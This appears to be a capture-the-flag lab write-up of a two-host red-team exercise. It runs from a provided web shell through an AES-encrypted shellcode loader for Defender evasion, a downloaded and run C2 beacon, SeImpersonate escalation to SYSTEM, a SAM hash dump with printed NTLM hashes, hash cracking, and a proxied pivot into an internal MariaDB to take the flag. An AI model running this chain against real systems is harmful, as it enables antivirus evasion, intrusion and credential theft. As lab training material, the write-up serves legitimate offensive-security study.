# Objective
You are a member of the **Hack Smarter Red Team** and have been assigned to perform a black-box penetration test against a client's critical infrastructure. The scope is strictly limited to the following hostnames:

- **web.hacksmarter:** Public-facing Windows Web Server (Initial Access Point). **Windows Defender is enabled.**
- **sqlsrv.hacksmarter:** Internal Linux MySQL Database Server.

The exercise is considered **complete** upon successfully retrieval the final flag from `sqlsrv.hacksmarter`

Any activity outside of these two hosts or their associated network interfaces is strictly prohibited.

During the beginning of the engagement, another operator exploited a file upload vulnerability, and they have provided you with a web shell.

`http://web.hacksmarter/hacksmarter/shell.php?cmd=whoami`

# HTTP (80) (web.hacksmarter)

So since i know the initial access vector ill skip the scanning and go straight in

![](Pasted%20image%2020261217201247.png)

And just as a POC ill show the RCE

![](Pasted%20image%2020261217201336.png)

This user also has impersonate privs

# Beacon as `j.smith` in adaptix

So since defender is running ill spin up my c2

![](Pasted%20image%2020261217201643.png)

Ill start by making a listener on my machine on port 443

https://github.com/TeneBrae93/kairos_evader

Ill clone this repo, this is what ill use to bypass signature detection of defender

Then ill generate some shellcode

```python
❯❯❯ python3 kairos_evader.py --payload agent.x64.bin --exe updater.exe 

Kairos Evader - AES-256 Encrypted Shellcode Loader
Author: Tyler Ramsbey
https://kairos-sec.com

  [*] Shellcode size: 84,479 bytes
  [*] Encrypted size: 84,480 bytes
  [*] AES-256 Key:    2040f5806b0c4780cf3112511692c56367091f151949b04002c38553300222ae
  [*] IV:             1febe8148429f65991e8506f9c71530d
  [*] Converting encrypted payload to object file...
  [*] Compiling updater.exe (EXE)...

  [+] Success! Built updater.exe (217,274 bytes)
  [+] Format: EXE
  [+] Architecture: x64
  [+] Subsystem: windows (no console)
  [+] Unique binary — rebuild anytime for a fresh signature
```

Then ill use the evader to AES encrypt the payload and make it into an exe

```python
❯❯❯ python3 -m http.server 80                                         
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

![](Pasted%20image%2020261217202617.png)

First ill host the exe using a python web server, then fetch it using curl

![](Pasted%20image%2020261217202809.png)

Then ill just run it

![](Pasted%20image%2020261217202845.png)

I now have a beacon as this user

Now i can work on abusing SeImpersonate

# SYSTEM on `web.hacksmarter`

![](Pasted%20image%2020261217205727.png)

Ill first download a copy of deadpotato to my machine, then use execute assembly to re execute my beacon, now i have a beacon as SYSTEM

![](Pasted%20image%2020261217210141.png)

To make this easier ill now disable defender using SYSTEM privs

```python
+--- Task [073bc229] closed ----------------------------------------------------------+

[17/12 21:08:59] ethan [1773f3fa] beacon > lsadump_sam
[17/12 21:08:59] [*] BOF: lsadump::sam
[17/12 21:09:03] [*] Agent called server, sent [7.19 Kb]
[17/12 21:09:03] [+] BOF output

=== lsadump::sam ===
Syskey: 7ff59c2de730673ee730a674d4e9ac6a
[*] SAM key AES: DataLen=32
SAMKey: c75d75c7d7ba0a32d06a0ac01bb3aa84

Administrator:500:eec92e27ca5d0858fbcd1ed83bac6fae
Guest:501:<empty>
DefaultAccount:503:<empty>
WDAGUtilityAccount:504:d7da45674bae3a0476c0f64b67121f7d
student:1000:a908eaeebad5fc442b6c699cdc1fec88
j.smith:1002:54cea054826ad7e3ed45bad5e0b7dc42
b.morgan:1003:663d2f33b8b2f806eadd9373fa78d8af
p.richardson:1006:c2c67b565cbf45f1c6b47c9d20ab138b

[+] 8 user(s)
[17/12 21:09:03] [+] BOF finished

+--- Task [1773f3fa] closed ----------------------------------------------------------+
```

I can now dump the SAM and get the NTLM hashes for all the users

# Access as `p.richardson` on `sql.hacksmarter`

```python
❯❯❯ hashcat 'c2c67b565cbf45f1c6b47c9d20ab138b' /usr/share/wordlists/rockyou.txt -m 1000

c2c67b565cbf45f1c6b47c9d20ab138b:^^CThacker66
```

The hash cracked

![](Pasted%20image%2020261217211607.png)

Now ill start a socks proxy

```python
[ProxyList]
# add proxy here ...
# meanwile
# defaults set to "tor"
socks5 127.0.0.1 1080
```

Checking my proxychains config i can see it is on 1080

```python
❯❯❯ proxychains mysql -u p.richardson -p -h 10.1.125.192 --skip-ssl 
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Enter password: 
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.1.125.192:3306  ...  OK
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 33
Server version: 10.6.22-MariaDB-0ubuntu0.22.04.1 Ubuntu 22.04

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> 
```

Then ill connect to the internal DB, this is not accessible from the outside

```python
MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| hacksmarter_db     |
| information_schema |
+--------------------+
2 rows in set (5.650 sec)

MariaDB [(none)]>

MariaDB [(none)]> use hacksmarter_db
```

Ill have a look in this DB

```python
MariaDB [hacksmarter_db]> select * from final_config;
+----+-----------------+----------------------------------------+
| id | key_name        | key_value                              |
+----+-----------------+----------------------------------------+
|  1 | admin_api_token | FLAG{b64f49553d5c441652e95697a2c5949e} |
|  2 | system_status   | Operational                            |
+----+-----------------+----------------------------------------+
2 rows in set (6.440 sec)

MariaDB [hacksmarter_db]> 
```

I now have the flag



